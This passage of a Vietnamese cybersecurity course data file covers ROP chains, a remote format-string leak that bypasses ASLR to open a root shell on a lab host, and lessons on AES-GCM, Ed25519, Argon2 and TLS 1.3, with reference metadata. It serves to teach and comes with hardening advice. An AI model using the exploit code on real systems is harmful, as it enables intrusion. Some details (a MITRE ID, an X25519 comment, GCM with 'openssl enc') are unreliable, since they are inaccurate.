        "title": "Xây Dựng Chuỗi ROP (Return-Oriented Programming) & Bypass Bảo Vệ ASLR/NX",
        "duration": "5h 00m",
        "objective": "Vượt qua cơ chế cấm thực thi vùng stack (NX/DEP) bằng cách ghép các đoạn mã Gadget kết thúc bằng lệnh 'ret' để gọi system('/bin/sh').",
        "mitre": "T1055 - Return-Oriented Programming (ROP)",
        "cve": "Bypass Mitigations: DEP/NX and ASLR Exploitation",
        "theory": "Khi cờ NX (No-Execute) được bật, vùng stack không thể chứa mã thực thi. Kỹ thuật ROP tận dụng các đoạn mã ngắn có sẵn trong file binary hoặc thư viện libc kết thúc bằng lệnh 'ret' (gọi là Gadgets). Bằng cách sắp xếp các địa chỉ gadget trên stack, kẻ tấn công điều khiển các thanh ghi và gọi hàm system() của thư viện C mà không cần chèn shellcode mới.",
        "codeSnippet": "# Xây dựng chuỗi ROP bằng ROPgadget và pwntools:\n# Gadget 1: pop rdi ; ret  (Để nạp chuỗi \"/bin/sh\" vào tham số 1)\nPOP_RDI = 0x000000000040120b\nBIN_SH  = 0x0000000000404050\nSYSTEM  = 0x0000000000401030\n\nrop_chain = b\"A\" * 72\nrop_chain += p64(POP_RDI)\nrop_chain += p64(BIN_SH)\nrop_chain += p64(SYSTEM)",
        "codeLanguage": "python",
        "payloadExample": "ROPgadget --binary ./vuln_elf --ropchain",
        "secureSnippet": "// Khuyến nghị biên dịch với bảo vệ tối đa:\n// gcc -fPIE -pie -Wl,-z,relro,-z,now -fstack-protector-strong -o hardened_binary main.c",
        "quiz": {
          "question": "Lệnh hợp ngữ nào bắt buộc phải kết thúc ở cuối mỗi đoạn Gadget trong một chuỗi ROP Chain kinh điển?",
          "options": [
            "ret (Return)",
            "call",
            "jmp",
            "nop"
          ],
          "correct": 0,
          "explanation": "Mỗi ROP Gadget phải kết thúc bằng lệnh 'ret' để lấy địa chỉ của gadget tiếp theo từ đỉnh stack và tiếp tục chuỗi điều khiển."
        }
      },
      {
        "id": "s6",
        "title": "Thao Trường Binary Capstone: Khai Thác Dịch Vụ Mạng Network Daemon Chiếm Quyền Root",
        "duration": "4h 45m",
        "objective": "Dịch ngược một dịch vụ TCP daemon từ xa, bypass ASLR qua lỗi rò rỉ địa chỉ bộ nhớ (Info Leak) và mở interactive root shell.",
        "mitre": "T1203 & T1059 - Khai thác dịch vụ daemon từ xa",
        "cve": "Remote Network Daemon Exploitation Challenge",
        "theory": "Trong thử thách đỉnh cao này, học viên kết hợp toàn bộ kỹ năng: dịch ngược nhị phân từ xa, tìm lỗi Format String hoặc Off-by-one để rò rỉ địa chỉ Libc cơ sở (Libc Base Address Leak), tính toán offset của hàm system(), xây dựng ROP chain vượt qua ASLR và giành quyền kiểm soát máy chủ từ xa.",
        "codeSnippet": "from pwn import *\n# Kết nối dịch vụ từ xa\nconn = remote('10.10.14.89', 9001)\n# Bước 1: Trích xuất địa chỉ rò rỉ libc puts\nconn.recvuntil(b\"Enter Token:\")\nconn.sendline(b\"%15$p\")\nlibc_leak = int(conn.recvline().strip(), 16)\nlibc_base = libc_leak - 0x21bf7\n# Bước 2: Bắn ROP payload giành root shell\nconn.sendline(craft_rop(libc_base))\nconn.interactive()",
        "codeLanguage": "python",
        "payloadExample": "nc 10.10.14.89 9001",
        "secureSnippet": "# Phòng vệ toàn diện:\n# 1. Bật ASLR toàn hệ thống: echo 2 > /proc/sys/kernel/randomize_va_space\n# 2. Sử dụng Seccomp BPF lọc bỏ các syscall nguy hiểm",
        "quiz": {
          "question": "Cơ chế bảo vệ ASLR (Address Space Layout Randomization) thường bị kẻ tấn công vượt qua bằng phương pháp nào?",
          "options": [
            "Lợi dụng một lỗ hổng rò rỉ thông tin bộ nhớ (Information Leak) để tính toán địa chỉ gốc (Base Address)",
            "Chờ máy chủ khởi động lại",
            "Tăng kích thước gói tin gửi đi gấp đôi",
            "Sử dụng giao thức HTTPS thay vì HTTP"
          ],
          "correct": 0,
          "explanation": "ASLR ngẫu nhiên hóa vị trí nạp của thư viện, nhưng khoảng cách (offset) giữa các hàm trong cùng một thư viện luôn cố định. Khi rò rỉ được 1 địa chỉ, hacker tính được địa chỉ gốc và mọi hàm khác."
        }
      }
    ]
  },
  {
    "id": "mod-sec101",
    "code": "SEC-101",
    "category": "defensive",
    "track": "Kỹ Thuật Mật Mã / Phòng Thủ Mật Mã Ứng Dụng",
    "title": "Mật Mã Học Thực Hành, Giao Thức TLS/SSL & Hạ Tầng Khóa Công Khai PKI",
    "difficulty": "Cơ Bản",
    "difficultyKey": "novice",
    "duration": "12 Giờ Học",
    "lessonsCount": 4,
    "labsCount": 2,
    "enrolledCount": "4,680",
    "mitre": "T1573 / T1587.003",
    "cert": "Security+ / CISSP Domain 3",
    "cvssBase": "7.5 HIGH",
    "threatProfile": "Lỗ Hổng Thuật Toán Mã Hóa & Giả Mạo Chứng Chỉ Số",
    "description": "Nắm vững nguyên lý mật mã học đối xứng và bất đối xứng, thuật toán băm an toàn và chứng chỉ số X.509. Thực hành cấu hình an toàn cho AES-256-GCM, RSA, Elliptic Curves và giải mã bắt tay TLS 1.3.",
    "labLink": "/labs",
    "labId": "lab-06",
    "syllabus": [
      {
        "id": "s1",
        "title": "Mã Hóa Khóa Đối Xứng: Chế Độ Khối Block Ciphers & Chuẩn AES-GCM",
        "duration": "2h 30m",
        "objective": "So sánh chế độ ECB, CBC và GCM, hiểu vì sao ECB không an toàn và làm chủ mã hóa chứng thực Galois/Counter Mode.",
        "mitre": "T1573 - Mã hóa kênh truyền thông tin",
        "cve": "CWE-327: Sử Dụng Thuật Toán Mật Mã Bị Lỗi Thời (ECB Mode Penguin)",
        "theory": "AES là thuật toán mã hóa khối tiêu chuẩn toàn cầu. Tuy nhiên, chế độ hoạt động (Block Cipher Mode) quyết định độ an toàn thực tế. Chế độ ECB mã hóa các khối dữ liệu giống nhau thành bản mã giống hệt nhau, làm lộ hình dáng và cấu trúc của dữ liệu ban đầu. Chế độ AES-GCM vừa mã hóa vừa cung cấp tính toàn vẹn (Authenticated Encryption with Associated Data - AEAD).",
        "codeSnippet": "// Mã hóa an toàn với Node.js Crypto (AES-256-GCM):\nconst crypto = require('crypto');\n\nfunction encrypt(text, secretKey) {\n  const iv = crypto.randomBytes(12); // Chuẩn IV 12 bytes cho GCM\n  const cipher = crypto.createCipheriv('aes-256-gcm', secretKey, iv);\n  let encrypted = cipher.update(text, 'utf8', 'hex');\n  encrypted += cipher.final('hex');\n  const authTag = cipher.getAuthTag().toString('hex');\n  return { iv: iv.toString('hex'), encrypted, authTag };\n}",
        "codeLanguage": "javascript",
        "payloadExample": "openssl enc -aes-256-gcm -in secret.txt -out secret.enc -k MyStrongPass",
        "secureSnippet": "// Luôn sử dụng AES-256-GCM hoặc ChaCha20-Poly1305\n// Tuyệt đối không bao giờ tái sử dụng cùng một cặp (Key, IV) trong chế độ GCM",
        "quiz": {
          "question": "Tại sao chế độ mã hóa AES-ECB (Electronic Codebook) TUYỆT ĐỐI KHÔNG ĐƯỢC PHÉP sử dụng cho dữ liệu lớn hơn 16 bytes?",
          "options": [
            "Các khối dữ liệu đầu vào giống nhau sẽ sinh ra các khối bản mã giống hệt nhau, làm lộ quy luật dữ liệu gốc",
            "ECB chạy quá chậm so với CBC",
            "ECB chỉ hỗ trợ mật khẩu 8 ký tự",
            "ECB yêu cầu kết nối Internet liên tục"
          ],
          "correct": 0,
          "explanation": "ECB mã hóa từng khối độc lập mà không dùng vector khởi tạo (IV). Do đó, các khối plain-text giống nhau tạo ra cipher-text giống hệt nhau (minh chứng qua hình ảnh chú chim cánh cụt ECB Penguin nổi tiếng)."
        }
      },
      {
        "id": "s2",
        "title": "Mật Mã Khóa Bất Đối Xứng: RSA, Trao Đổi Khóa Diffie-Hellman & Đường Cong Elliptic (ECC)",
        "duration": "3h 15m",
        "objective": "Hiểu cặp khóa Public/Private, số học modulo, trao đổi khóa ECDH và nguyên lý bảo mật tương lai Forward Secrecy.",
        "mitre": "T1573 - Mật mã bất đối xứng",
        "cve": "Cryptographic Key Exchange & Forward Secrecy",
        "theory": "Mật mã bất đối xứng sử dụng cặp khóa khác nhau: Khóa công khai (Public Key) dùng để mã hóa hoặc kiểm tra chữ ký, Khóa bí mật (Private Key) dùng để giải mã hoặc tạo chữ ký số. Đường cong Elliptic (ECC / Curve25519) cung cấp độ an toàn tương đương RSA 3072-bit nhưng với kích thước khóa chỉ 256-bit, tiết kiệm băng thông và tăng tốc xử lý.",
        "codeSnippet": "// Tạo cặp khóa Elliptic Curve X25519 an toàn trong OpenSSL:\nopenssl genpkey -algorithm ED25519 -out private_key.pem\nopenssl pkey -in private_key.pem -pubout -out public_key.pem",
        "codeLanguage": "bash",
        "payloadExample": "ssh-keygen -t ed25519 -C \"admin@cyber-range.vn\"",
        "secureSnippet": "// Khuyến nghị quản trị khóa:\n// 1. Chuyển đổi từ RSA 2048 sang Ed25519 hoặc RSA 4096-bit\n// 2. Kích hoạt Ephemeral Diffie-Hellman (ECDHE) để đảm bảo Perfect Forward Secrecy",
        "quiz": {
          "question": "Tính chất nào (Perfect Forward Secrecy - PFS) đảm bảo rằng các phiên giao tiếp đã ghi lại trong quá khứ không thể bị giải mã ngay cả khi khóa bí mật của server bị đánh cắp sau này?",
          "options": [
            "Tạo khóa phiên tạm thời (Ephemeral Session Keys) duy nhất cho mỗi phiên kết nối",
            "Sử dụng mật khẩu dài hơn 50 ký tự",
            "Mã hóa file bằng phần mềm WinRAR",
            "Đổi địa chỉ IP máy chủ hàng tuần"
          ],
          "correct": 0,
          "explanation": "Perfect Forward Secrecy (PFS) sử dụng các tham số Diffie-Hellman tạm thời (Ephemeral ECDHE) và hủy khóa phiên ngay sau khi kết thúc, khiến việc lộ khóa private dài hạn của server không thể giải mã các phiên cũ."
        }
      },
      {
        "id": "s3",
        "title": "Thuật Toán Băm Mật Mã & Cơ Chế Chữ Ký Khối HMAC Chống Giả Mạo",
        "duration": "2h 45m",
        "objective": "Phân biệt hàm băm nhanh (SHA-256) và hàm băm mật khẩu chậm có salt (Argon2, bcrypt), và ký số API bằng HMAC-SHA256.",
        "mitre": "T1003 - Tấn công bẻ khóa mật khẩu đã băm",
        "cve": "CWE-328: Sử Dụng Hàm Băm Yếu (MD5 / SHA1 Collisions)",
        "theory": "Hàm băm là hàm một chiều không thể đảo ngược. MD5 và SHA-1 đã bị phá vỡ hoàn toàn bởi các cuộc tấn công tìm xung đột (Collision Attack). Khi lưu trữ mật khẩu người dùng, TUYỆT ĐỐI KHÔNG dùng SHA-256 vì GPU có thể tính toán hàng tỷ hash mỗi giây. Bắt buộc phải sử dụng các thuật toán chậm có kiểm soát bộ nhớ như Argon2id hoặc bcrypt.",
        "codeSnippet": "// Xác thực chữ ký HMAC-SHA256 bảo vệ Webhook:\nconst crypto = require('crypto');\n\nfunction verifyWebhook(payload, signature, secret) {\n  const hmac = crypto.createHmac('sha256', secret);\n  const calculated = 'sha256=' + hmac.update(payload).digest('hex');\n  // So sánh chuỗi an toàn chống Timing Attack:\n  return crypto.timingSafeEqual(Buffer.from(signature), Buffer.from(calculated));\n}",
        "codeLanguage": "javascript",
        "payloadExample": "echo -n \"user=admin&role=root\" | openssl dgst -sha256 -hmac \"SecretKey\"",
        "secureSnippet": "// Băm mật khẩu người dùng chuẩn Argon2id:\nconst argon2 = require('argon2');\nconst hash = await argon2.hash(password, {\n  type: argon2.argon2id,\n  memoryCost: 65536, // 64 MB RAM\n  timeCost: 3        // 3 iterations\n});",
        "quiz": {
          "question": "Thuật toán băm mật khẩu nào đã giành chiến thắng trong Cuộc thi Hashing Mật khẩu Quốc tế (PHC) và được khuyến nghị sử dụng hàng đầu hiện nay?",
          "options": [
            "Argon2 (đặc biệt là biến thể Argon2id)",
            "MD5",
            "SHA-256",
            "DES"
          ],
          "correct": 0,
          "explanation": "Argon2 là chuẩn mã hóa mật khẩu hiện đại nhất, kết hợp khả năng chống tấn công brute-force bằng GPU lẫn tấn công Trade-off bộ nhớ/thời gian."
        }
      },
      {
        "id": "s4",
        "title": "Hạ Tầng Khóa Công Khai PKI, Nhà Xác Thực CA & Giải Mã Bắt Tay TLS 1.3",
        "duration": "3h 30m",
        "objective": "Kiểm tra chuỗi chứng chỉ X.509, phát hiện chứng chỉ bị thu hồi/hết hạn và hiểu quy trình tối ưu hóa bắt tay 1-RTT của TLS 1.3.",
        "mitre": "T1587.003 - Chứng chỉ số giả mạo",
        "cve": "TLS Protocol Downgrade Attacks & Certificate Validation",
        "theory": "Hạ tầng khóa công khai (PKI) dựa trên các tổ chức chứng thực Certificate Authorities (CA) đáng tin cậy. TLS 1.3 loại bỏ hoàn toàn các thuật toán mật mã cũ không an toàn (RC4, 3DES, MD5, SHA-1) và cắt giảm quá trình bắt tay mật mã xuống chỉ còn 1 vòng truyền nhận (1-RTT), tăng tốc độ kết nối và bảo mật tuyệt đối.",
        "codeSnippet": "# Kiểm tra thông tin chứng chỉ SSL/TLS của máy chủ qua OpenSSL:\nopenssl s_client -connect bank.com:443 -servername bank.com -tls1_3",
        "codeLanguage": "bash",
        "payloadExample": "openssl x509 -in cert.crt -text -noout",
        "secureSnippet": "# Cấu hình Nginx bật TLS 1.3 và vô hiệu hóa TLS 1.0 / 1.1:\nssl_protocols TLSv1.2 TLSv1.3;\nssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256;\nssl_prefer_server_ciphers off;\nadd_header Strict-Transport-Security \"max-age=63072000; includeSubDomains; preload\" always;",
        "quiz": {
          "question": "Giao thức TLS 1.3 hiện đại yêu cầu bao nhiêu vòng truyền nhận (Round-Trip Time - RTT) để hoàn tất quá trình bắt tay thiết lập phiên mã hóa đầy đủ?",
          "options": [
            "1 RTT (và 0-RTT cho việc khôi phục phiên)",
            "3 RTT",
            "5 RTT",
            "Không cần RTT nào"
          ],
          "correct": 0,
          "explanation": "TLS 1.3 tối ưu hóa quá trình bắt tay từ 2 RTT (trong TLS 1.2) xuống còn 1 RTT duy nhất bằng cách gửi các tham số chia sẻ khóa Diffie-Hellman ngay trong gói tin ClientHello."
        }
      }
    ]
  }
]

const COURSE_SCHOLARLY_META = {
  "mod-web201": {
    bloomLevel: "Phân tích & Đánh giá",
    rfc: "RFC 9110 (HTTP Semantics) · OWASP ASVS v4.0",
    references: [
      { code: "RFC 9110", title: "HTTP Semantics — IETF Standard", url: "https://datatracker.ietf.org/doc/html/rfc9110" },
      { code: "OWASP ASVS", title: "Application Security Verification Standard v4.0", url: "https://owasp.org/www-project-application-security-verification-standard/" },
      { code: "MITRE T1190", title: "Exploit Public-Facing Application", url: "https://attack.mitre.org/techniques/T1190/" },
    ],
  },
  "mod-soc101": {
    bloomLevel: "Phân tích & Ứng phó",
    rfc: "NIST SP 800-61 Rev. 2 · RFC 5424 (Syslog)",
    references: [
      { code: "NIST 800-61", title: "Computer Security Incident Handling Guide", url: "https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final" },
      { code: "RFC 5424", title: "The Syslog Protocol — IETF", url: "https://datatracker.ietf.org/doc/html/rfc5424" },
      { code: "Sigma Spec", title: "Generic Signature Format for SIEM Systems", url: "https://sigmahq.io/" },
    ],
  },
  "mod-net301": {
    bloomLevel: "Phân tích & Điều tra số",
    rfc: "RFC 9293 (TCP) · RFC 826 (ARP) · RFC 1035 (DNS)",
    references: [
      { code: "RFC 9293", title: "Transmission Control Protocol (TCP)", url: "https://datatracker.ietf.org/doc/html/rfc9293" },
      { code: "RFC 826", title: "Ethernet Address Resolution Protocol (ARP)", url: "https://datatracker.ietf.org/doc/html/rfc826" },
      { code: "NIST 800-86", title: "Guide to Integrating Forensic Techniques into Incident Response", url: "https://csrc.nist.gov/publications/detail/sp/800-86/final" },
    ],
  },
  "mod-cld401": {
    bloomLevel: "Đánh giá & Kiến trúc",
    rfc: "CIS Kubernetes v1.8 · NIST SP 800-204 · RFC 3927",
    references: [
      { code: "RFC 3927", title: "Dynamic Configuration of IPv4 Link-Local Addresses", url: "https://datatracker.ietf.org/doc/html/rfc3927" },
      { code: "NIST 800-204", title: "Security Strategies for Microservices-based Systems", url: "https://csrc.nist.gov/publications/detail/sp/800-204/final" },
      { code: "MITRE T1611", title: "Escape to Host — Container Security", url: "https://attack.mitre.org/techniques/T1611/" },
    ],
  },
  "mod-rev501": {
    bloomLevel: "Tổng hợp & Sáng tạo",
    rfc: "System V AMD64 ABI · CWE-121 / CWE-787",
    references: [
      { code: "CWE-121", title: "Stack-based Buffer Overflow — MITRE CWE", url: "https://cwe.mitre.org/data/definitions/121.html" },
      { code: "CWE-787", title: "Out-of-bounds Write — MITRE CWE Top 25", url: "https://cwe.mitre.org/data/definitions/787.html" },
      { code: "NIST 800-53", title: "SI-16 Memory Protection Controls", url: "https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final" },
    ],
  },
  "mod-sec101": {
    bloomLevel: "Thông hiểu & Phân tích",
    rfc: "RFC 8446 (TLS 1.3) · NIST SP 800-38D · RFC 9106",
    references: [
      { code: "RFC 8446", title: "The Transport Layer Security (TLS) Protocol Version 1.3", url: "https://datatracker.ietf.org/doc/html/rfc8446" },
      { code: "NIST 800-38D", title: "Recommendation for Galois/Counter Mode (GCM)", url: "https://csrc.nist.gov/publications/detail/sp/800-38d/final" },
      { code: "RFC 9106", title: "Argon2 Memory-Hard Function for Password Hashing", url: "https://datatracker.ietf.org/doc/html/rfc9106" },
    ],
  },
}

const LESSON_SCHOLARLY_META = {
  "mod-web201:s1": {
    bloomLevel: "Thông hiểu & Phân tích",
    rfc: "RFC 9110 · WHATWG Fetch CORS",
    references: [
      { code: "RFC 9110", title: "HTTP Semantics — Header & Origin Model", url: "https://datatracker.ietf.org/doc/html/rfc9110" },
      { code: "CWE-942", title: "Permissive Cross-domain Policy with Untrusted Domains", url: "https://cwe.mitre.org/data/definitions/942.html" },
    ],
  },
  "mod-web201:s2": {
    bloomLevel: "Phân tích & Vận dụng",
    rfc: "OWASP ASVS §5.3 · CWE-89",
    references: [
      { code: "CWE-89", title: "Improper Neutralization of Special Elements in SQL Command", url: "https://cwe.mitre.org/data/definitions/89.html" },
      { code: "OWASP SQLi", title: "Query Parameterization & AST Separation Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html" },
    ],
  },
  "mod-web201:s3": {
    bloomLevel: "Phân tích & Vận dụng",
    rfc: "W3C CSP Level 3 · CWE-79",
    references: [
      { code: "CWE-79", title: "Improper Neutralization of Input During Web Page Generation", url: "https://cwe.mitre.org/data/definitions/79.html" },
      { code: "W3C CSP3", title: "Content Security Policy Level 3 Specification", url: "https://www.w3.org/TR/CSP3/" },
    ],
  },
  "mod-web201:s4": {
    bloomLevel: "Phân tích & Đánh giá",
    rfc: "RFC 3927 (169.254.0.0/16) · CWE-918",
    references: [
      { code: "RFC 3927", title: "Dynamic Configuration of IPv4 Link-Local Addresses", url: "https://datatracker.ietf.org/doc/html/rfc3927" },
      { code: "CWE-918", title: "Server-Side Request Forgery (SSRF)", url: "https://cwe.mitre.org/data/definitions/918.html" },
    ],
  },
  "mod-web201:s5": {
    bloomLevel: "Đánh giá & Kiểm toán",
    rfc: "OWASP API1:2023 · CWE-639",
    references: [
      { code: "CWE-639", title: "Authorization Bypass Through User-Controlled Key", url: "https://cwe.mitre.org/data/definitions/639.html" },
      { code: "OWASP API1", title: "Broken Object Level Authorization (BOLA)", url: "https://owasp.org/API-Security/" },
    ],
  },
  "mod-web201:s6": {
    bloomLevel: "Tổng hợp & Sáng tạo",
    rfc: "NIST SP 800-207 (Zero Trust) · MITRE T1190",
    references: [
      { code: "NIST 800-207", title: "Zero Trust Architecture", url: "https://csrc.nist.gov/publications/detail/sp/800-207/final" },
      { code: "MITRE T1190", title: "Exploit Public-Facing Application", url: "https://attack.mitre.org/techniques/T1190/" },
    ],
  },
  "mod-soc101:s1": {
    bloomLevel: "Thông hiểu",
    rfc: "NIST SP 800-61 Rev. 2 · RFC 5424",
    references: [
      { code: "NIST 800-61", title: "Computer Security Incident Handling Guide", url: "https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final" },
      { code: "MITRE T1078", title: "Valid Accounts Detection", url: "https://attack.mitre.org/techniques/T1078/" },
    ],
  },
  "mod-soc101:s2": {
    bloomLevel: "Phân tích",
    rfc: "NIST SP 800-92 · Sysmon v4.90",
    references: [
      { code: "NIST 800-92", title: "Guide to Computer Security Log Management", url: "https://csrc.nist.gov/publications/detail/sp/800-92/final" },
      { code: "MITRE T1059", title: "Command and Scripting Interpreter: PowerShell", url: "https://attack.mitre.org/techniques/T1059/001/" },
    ],
  },
  "mod-soc101:s3": {
    bloomLevel: "Vận dụng & Tổng hợp",
    rfc: "Sigma Detection Format v2.0",
    references: [
      { code: "SigmaHQ", title: "Generic Signature Format for SIEM Systems", url: "https://sigmahq.io/" },
      { code: "MITRE T1059", title: "PowerShell Script Block Detection", url: "https://attack.mitre.org/techniques/T1059/001/" },
    ],
  },
  "mod-soc101:s4": {
    bloomLevel: "Phân tích & Đánh giá",
    rfc: "NIST SP 800-53 AC-6 · MITRE T1548",
    references: [
      { code: "MITRE T1548", title: "Abuse Elevation Control Mechanism", url: "https://attack.mitre.org/techniques/T1548/" },
      { code: "NIST AC-6", title: "Principle of Least Privilege", url: "https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final" },
    ],
  },
  "mod-soc101:s5": {
    bloomLevel: "Đánh giá & Ứng phó",
    rfc: "NISTIR 8374 (Ransomware) · NIST SP 800-61r2",
    references: [
      { code: "NISTIR 8374", title: "Ransomware Risk Management Profile", url: "https://csrc.nist.gov/publications/detail/nistir/8374/final" },
      { code: "MITRE T1486", title: "Data Encrypted for Impact", url: "https://attack.mitre.org/techniques/T1486/" },
    ],
  },
  "mod-net301:s1": {
    bloomLevel: "Thông hiểu & Phân tích",
    rfc: "RFC 9293 (TCP) · RFC 791 (IPv4)",
    references: [
      { code: "RFC 9293", title: "Transmission Control Protocol (TCP)", url: "https://datatracker.ietf.org/doc/html/rfc9293" },
      { code: "MITRE T1040", title: "Network Sniffing", url: "https://attack.mitre.org/techniques/T1040/" },
    ],
  },
  "mod-net301:s2": {
    bloomLevel: "Phân tích",
    rfc: "RFC 9293 §3.1 (TCP Control Bits)",
    references: [
      { code: "RFC 9293", title: "TCP Segment Header Flags & State Transitions", url: "https://datatracker.ietf.org/doc/html/rfc9293" },
      { code: "MITRE T1046", title: "Network Service Discovery", url: "https://attack.mitre.org/techniques/T1046/" },
    ],
  },
  "mod-net301:s3": {
    bloomLevel: "Phân tích & Phòng thủ",
    rfc: "RFC 826 (ARP) · RFC 5227 (IPv4 ACD)",
    references: [
      { code: "RFC 826", title: "An Ethernet Address Resolution Protocol", url: "https://datatracker.ietf.org/doc/html/rfc826" },
      { code: "CWE-300", title: "Channel Accessible by Non-Endpoint", url: "https://cwe.mitre.org/data/definitions/300.html" },
    ],
  },
  "mod-net301:s4": {
    bloomLevel: "Phân tích & Đánh giá",
    rfc: "RFC 1035 (DNS) · RFC 8484 (DoH)",
    references: [
      { code: "RFC 1035", title: "Domain Names — Implementation and Specification", url: "https://datatracker.ietf.org/doc/html/rfc1035" },
      { code: "MITRE T1071", title: "Application Layer Protocol: DNS", url: "https://attack.mitre.org/techniques/T1071/004/" },
    ],
  },
  "mod-net301:s5": {
    bloomLevel: "Tổng hợp & Điều tra",
    rfc: "NIST SP 800-86 · IETF PCAPng",
    references: [
      { code: "NIST 800-86", title: "Forensic Techniques for Incident Response", url: "https://csrc.nist.gov/publications/detail/sp/800-86/final" },
      { code: "MITRE T1048", title: "Exfiltration Over Alternative Protocol", url: "https://attack.mitre.org/techniques/T1048/" },
    ],
  },
  "mod-cld401:s1": {
    bloomLevel: "Thông hiểu & Phân tích",
    rfc: "NIST SP 800-162 (ABAC) · AWS IAM Spec",
    references: [
      { code: "NIST 800-162", title: "Guide to Attribute Based Access Control (ABAC)", url: "https://csrc.nist.gov/publications/detail/sp/800-162/final" },
      { code: "MITRE T1078", title: "Valid Accounts: Cloud Accounts", url: "https://attack.mitre.org/techniques/T1078/004/" },
    ],
  },
  "mod-cld401:s2": {
    bloomLevel: "Phân tích & Khai thác",
    rfc: "NIST SP 800-53 AC-2 · CWE-269",
    references: [
      { code: "CWE-269", title: "Improper Privilege Management", url: "https://cwe.mitre.org/data/definitions/269.html" },
      { code: "MITRE T1548", title: "Abuse Elevation Control Mechanism", url: "https://attack.mitre.org/techniques/T1548/" },
    ],
  },
  "mod-cld401:s3": {
    bloomLevel: "Đánh giá & Kiểm toán",
    rfc: "ISO/IEC 27017 · CWE-284",
    references: [
      { code: "CWE-284", title: "Improper Access Control", url: "https://cwe.mitre.org/data/definitions/284.html" },
      { code: "MITRE T1530", title: "Data from Cloud Storage", url: "https://attack.mitre.org/techniques/T1530/" },
    ],
  },
  "mod-cld401:s4": {
    bloomLevel: "Kiến trúc & Bảo vệ",
    rfc: "CIS Kubernetes Benchmark v1.8",
    references: [
      { code: "K8s PSS", title: "Kubernetes Pod Security Standards", url: "https://kubernetes.io/docs/concepts/security/pod-security-standards/" },
      { code: "MITRE T1611", title: "Escape to Host", url: "https://attack.mitre.org/techniques/T1611/" },
    ],
  },
  "mod-cld401:s5": {
    bloomLevel: "Phân tích & Tổng hợp",
    rfc: "Linux namespaces(7) · cgroups(7)",
    references: [
      { code: "CVE-2022-0492", title: "Linux Kernel cgroups release_agent Privilege Escalation", url: "https://nvd.nist.gov/vuln/detail/CVE-2022-0492" },
      { code: "MITRE T1611", title: "Escape to Host — Container Breakout", url: "https://attack.mitre.org/techniques/T1611/" },
    ],
  },
  "mod-cld401:s6": {
    bloomLevel: "Tổng hợp & Đánh giá",
    rfc: "RFC 3927 (IMDS) · NIST SP 800-204",
    references: [
      { code: "RFC 3927", title: "IPv4 Link-Local Addressing (169.254.169.254)", url: "https://datatracker.ietf.org/doc/html/rfc3927" },
      { code: "MITRE T1538", title: "Cloud Service Dashboard & Metadata Discovery", url: "https://attack.mitre.org/techniques/T1538/" },
    ],
  },
  "mod-rev501:s1": {
    bloomLevel: "Thông hiểu",
    rfc: "System V AMD64 ABI Specification",
    references: [
      { code: "AMD64 ABI", title: "System V Application Binary Interface (x86-64)", url: "https://refspecs.linuxbase.org/elf/x86_64-abi-0.99.pdf" },
      { code: "MITRE T1203", title: "Exploitation for Client Execution", url: "https://attack.mitre.org/techniques/T1203/" },
    ],
  },
  "mod-rev501:s2": {
    bloomLevel: "Phân tích",
    rfc: "ELF Specification v1.2 · CWE-242",
    references: [
      { code: "CWE-242", title: "Use of Inherently Dangerous Function (gets/strcpy)", url: "https://cwe.mitre.org/data/definitions/242.html" },
      { code: "MITRE T1027", title: "Obfuscated Files or Information", url: "https://attack.mitre.org/techniques/T1027/" },
    ],
  },
  "mod-rev501:s3": {
    bloomLevel: "Vận dụng & Phân tích",
    rfc: "CWE-121 · CWE-787 · Stack Protector",
    references: [
      { code: "CWE-121", title: "Stack-based Buffer Overflow", url: "https://cwe.mitre.org/data/definitions/121.html" },
      { code: "CWE-787", title: "Out-of-bounds Write", url: "https://cwe.mitre.org/data/definitions/787.html" },
    ],
  },
  "mod-rev501:s4": {
    bloomLevel: "Tổng hợp & Sáng tạo",
    rfc: "Linux x86_64 Syscall ABI · CWE-170",
    references: [
      { code: "CWE-170", title: "Improper Null Termination", url: "https://cwe.mitre.org/data/definitions/170.html" },
      { code: "MITRE T1059", title: "Command and Scripting Interpreter", url: "https://attack.mitre.org/techniques/T1059/" },
    ],
  },
  "mod-rev501:s5": {
    bloomLevel: "Tổng hợp & Đánh giá",
    rfc: "NIST SP 800-53 SI-16 · DEP/NX & ASLR",
    references: [
      { code: "MITRE T1055", title: "Process & Code Execution Control Bypass", url: "https://attack.mitre.org/techniques/T1055/" },
      { code: "NIST SI-16", title: "Memory Protection Controls", url: "https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final" },
    ],
  },
  "mod-rev501:s6": {
    bloomLevel: "Đánh giá & Sáng tạo",
    rfc: "Linux ASLR / Seccomp-BPF Specification",
    references: [
      { code: "CWE-134", title: "Use of Externally-Controlled Format String", url: "https://cwe.mitre.org/data/definitions/134.html" },
      { code: "MITRE T1203", title: "Exploitation for Client/Server Execution", url: "https://attack.mitre.org/techniques/T1203/" },
    ],
  },
  "mod-sec101:s1": {
    bloomLevel: "Thông hiểu & Phân tích",
    rfc: "NIST SP 800-38D (GCM) · FIPS 197 (AES)",
    references: [
      { code: "NIST 800-38D", title: "Recommendation for Block Cipher Modes: GCM and GMAC", url: "https://csrc.nist.gov/publications/detail/sp/800-38d/final" },
      { code: "CWE-327", title: "Use of a Broken or Risky Cryptographic Algorithm", url: "https://cwe.mitre.org/data/definitions/327.html" },
    ],
  },
  "mod-sec101:s2": {
    bloomLevel: "Phân tích & Đánh giá",
    rfc: "RFC 7748 (X25519) · RFC 8032 (Ed25519)",
    references: [
      { code: "RFC 7748", title: "Elliptic Curves for Security (X25519 / X448)", url: "https://datatracker.ietf.org/doc/html/rfc7748" },
      { code: "RFC 8032", title: "Edwards-Curve Digital Signature Algorithm (EdDSA)", url: "https://datatracker.ietf.org/doc/html/rfc8032" },
    ],
  },
  "mod-sec101:s3": {
    bloomLevel: "Vận dụng & Phòng thủ",
    rfc: "RFC 9106 (Argon2) · RFC 2104 (HMAC)",
    references: [
      { code: "RFC 9106", title: "Argon2 Memory-Hard Function for Password Hashing", url: "https://datatracker.ietf.org/doc/html/rfc9106" },
      { code: "CWE-328", title: "Use of Weak Hash", url: "https://cwe.mitre.org/data/definitions/328.html" },
    ],
  },
  "mod-sec101:s4": {
    bloomLevel: "Phân tích & Đánh giá",
